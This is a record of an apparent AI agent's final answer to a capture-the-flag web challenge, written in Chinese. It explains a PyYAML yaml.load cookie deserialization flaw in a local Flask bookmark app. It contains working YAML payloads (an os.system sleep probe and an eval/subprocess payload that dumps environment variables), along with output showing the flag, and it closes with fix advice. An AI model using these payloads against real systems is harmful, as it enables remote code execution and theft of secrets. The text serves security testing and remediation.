# Action Call Record

## Action

- Name: directly_answer
- Human Readable Thought: 

## Params

```json
{"@action":"directly_answer","answer_payload":"## 结论\n\n**flag{ed791869-404b-453f-bf8e-86a09040af65}**\n\n## 漏洞\n\n`bookmarks` Cookie 被服务端用 PyYAML `yaml.load` 反序列化，无签名/过滤 → **未认证远程命令执行（CRITICAL）**。\n\n- 目标：`http://127.0.0.1:32983/`（Apache/2.4.67 + Flask 书签应用）\n- 触发点：`GET /list` 的 `Cookie: bookmarks=\u003cbase64\u003e`\n- 默认值 `bookmarks=W10K` 即 base64 的 `[]`\n\n## 复现链\n\n1. **格式识别（区分性对照）**\n   - `bookmarks=base64([{\"name\":\"AAA\",\"url\":\"http://...\"}])` → 200，条目正常渲染\n   - `bookmarks=base64(pickle.dumps(...))` / `bookmarks=!!!!` → 500\n   - 结论：解析器接受 JSON 结构的 YAML，不是 pickle\n2. **RCE 确认（时延注入）**\n   ```yaml\n   !!python/object/apply:os.system [\"sleep 6\"]\n   ```\n   经 base64 放入 Cookie，`GET /list` 返回 500 但耗时 **6022 ms**，证明对象构造被执行。\n3. **命令回显扩展**\n   ```yaml\n   !!python/object/apply:builtins.eval\n   - |\n     [{'name':'FLAGENV','url':__import__('subprocess').check_output(['env']).decode()}]\n   ```\n   base64 后作为 `bookmarks` 提交，`GET /list` 返回 200，模板把返回值当书签列表渲染，`\u003ca href\u003e` 中直接输出进程 env：\n   ```\n   HOSTNAME=1cb2b33603f4\n   APACHE_RUN_USER=www-data\n   HOME=/var/www\n   FLAG=flag{ed791869-404b-453f-bf8e-86a09040af65}\n   ```\n\n## 修复建议\n\n- 禁止反序列化客户端数据：改用 `json.loads` 或 `yaml.safe_load`，彻底禁用 `!!python/object/apply`\n- Cookie 使用 `itsdangerous` 签名或改服务端会话存储\n- flag 等密钥移出进程环境变量，Web 进程降权运行\n\n风险已上报风险库（CRITICAL / rce @ 127.0.0.1:32983/list，risk_hash `a9500ce4f15518c8e02e0b4ae5cefbd3`），证据已沉淀为 `yaml-cookie-deser-rce-32983`。","identifier":"deliver_flag"}
```

